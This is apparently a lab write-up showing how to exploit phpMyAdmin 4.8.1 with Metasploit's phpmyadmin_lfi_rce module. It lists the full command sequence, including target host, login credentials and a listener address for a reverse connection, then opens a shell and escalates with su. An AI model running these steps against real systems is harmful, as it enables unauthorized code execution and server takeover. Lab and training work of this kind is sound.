# How to Find Exploits Associated with phpMyAdmin
Access the Metasploit console by running this command:

`msfconsole`

Then to find the exploits associated with phpmyadmin run this:

`search phpmyadmin`

For this lab the exploit I used was phpmyadmin_lfi_rce. This exploit takes advantage of a vulnerability in phpMyAdmin 4.8.1 that allows an authenticated user to execute arbitrary code on the server, giving me a foothold on the target machine.

To change the set instructions for this exploit so we can run it you have to use this command: 

`use exploit/multi/http/phpmyadmin_lfi_rce`

Then run these commands to change the set instructions:

`set RHOSTS 10.0.5.28`

`set RPORT 80`

`set TARGETURI /phpmyadmin/`

`set USERNAME gandalf`

`set PASSWORD shallnotpass`

`set LHOST <your ip addr>`

`set LPORT <free port number>`

Then run the exploit using:

`run`

You can then invoke a shell by running: 

`shell -t`

Then you can run this command which will prompt you to input the accounts password to gain root access on Nancurinir:

`su gandalf`